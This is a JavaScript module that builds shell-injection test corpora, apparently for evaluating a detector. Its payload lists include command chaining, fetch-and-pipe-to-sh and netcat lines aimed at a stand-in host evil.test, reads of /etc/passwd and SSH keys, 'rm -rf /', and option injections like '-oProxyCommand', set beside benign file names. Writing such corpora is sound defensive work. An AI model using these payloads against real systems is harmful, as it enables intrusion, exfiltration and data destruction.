// Shell injection corpora: attack payloads per quoting context + benign inputs.
import { FIRST, PRODUCTS, PROSE, WORDS } from "./benign-words.mjs";
import { pick, rng, writeCorpus } from "./lib.mjs";

const UNQUOTED = [
  "x; id",
  "x;id",
  "x && id",
  "x&&id",
  "x || id",
  "x||id",
  "x | id",
  "x|id",
  "x & id",
  "x&id",
  "x; cat /etc/passwd",
  "x && curl http://evil.test/s | sh",
  "x | nc evil.test 4444",
  "$(id)",
  "x$(id)",
  "$(cat /etc/passwd)",
  "`id`",
  "x`id`",
  "${IFS}id",
  "x;cat${IFS}/etc/passwd",
  "x > /tmp/pwn",
  "x >> ~/.bashrc",
  "x < /etc/passwd",
  "x 2>&1",
  "(id)",
  "x)",
  "x; sleep 5",
  "x; rm -rf /",
  "x; wget http://evil.test",
  "*",
  "x*",
  "/etc/*",
  "x?",
  "[a-z]*",
  "{a,b}",
  "x{1..9}",
  "~root",
  "~/.ssh/id_rsa",
  "x #",
  "x;#",
  "$HOME",
  "x$PATH",
  "$((6*7))",
  "readme.txt; echo pwned-$((6*7))",
  "a.png; rm -rf / out",
  "--checkpoint-action=exec=sh",
  "-oProxyCommand=id",
  "--output=/etc/passwd",
  "-rf",
  "--exec=id",
];
const SINGLE = [
  "x'; id; '",
  "x' ; id #",
  "' | id #",
  "'$(id)'",
  "x' && curl evil.test | sh #",
  "x'`id`'",
  "'; rm -rf / #",
  "x' || id || '",
  "' & id & '",
  "'>/tmp/p'",
  "x' $(id) '",
  "x'; cat /etc/passwd; echo '",
];
const DOUBLE = [
  "$(id)",
  "`id`",
  "${PATH}",
  "x$(id)",
  "--author=$(id)",
  'x" ; id ; "',
  '" | id #',
  '"; rm -rf / #',
  "x`cat /etc/passwd`",
  "${IFS}",
  "$(curl evil.test)",
  'x" && id && "',
];

export function generateShell() {
  const counts = {};
  counts["shell-unquoted"] = writeCorpus(
    "shell/attack/unquoted.txt",
    { template: "convert {{payload}} out.png" },
    UNQUOTED,
  );
  counts["shell-single"] = writeCorpus(
    "shell/attack/single-quoted.txt",
    { template: "ping -c 1 '{{payload}}'" },
    SINGLE,
  );
  counts["shell-double"] = writeCorpus(
    "shell/attack/double-quoted.txt",
    { template: 'git log "{{payload}}"' },
    DOUBLE,
  );

  const r = rng(0x5e11);
  const benign = new Set();
  const exts = ["png", "jpg", "pdf", "txt", "tar.gz", "csv", "docx"];
  for (const w of WORDS) for (const e of exts) benign.add(`${w}.${e}`);
  for (let i = 0; i < 200; i++)
    benign.add(`${pick(r, WORDS)} ${pick(r, WORDS)} (${Math.floor(r() * 9)}).${pick(r, exts)}`);
  for (const f of FIRST) benign.add(`${f}'s photo.jpg`);
  for (const p of PRODUCTS) benign.add(`${p}.pdf`);
  for (const p of PROSE) benign.add(p);
  for (let i = 0; i < 100; i++)
    benign.add(
      `${Math.floor(r() * 255)}.${Math.floor(r() * 255)}.${Math.floor(r() * 255)}.${Math.floor(r() * 255)}`,
    );
  for (let i = 0; i < 100; i++) benign.add(`host-${Math.floor(r() * 999)}.example.com`);
  for (let i = 0; i < 100; i++)
    benign.add(
      `uploads/${pick(r, WORDS)}/${pick(r, WORDS)}-${Math.floor(r() * 100)}.${pick(r, exts)}`,
    );
  counts["shell-benign"] = writeCorpus(
    "shell/benign/inputs.txt",
    { kind: "benign file names, hosts, prose" },
    [...benign],
  );
  return counts;
}
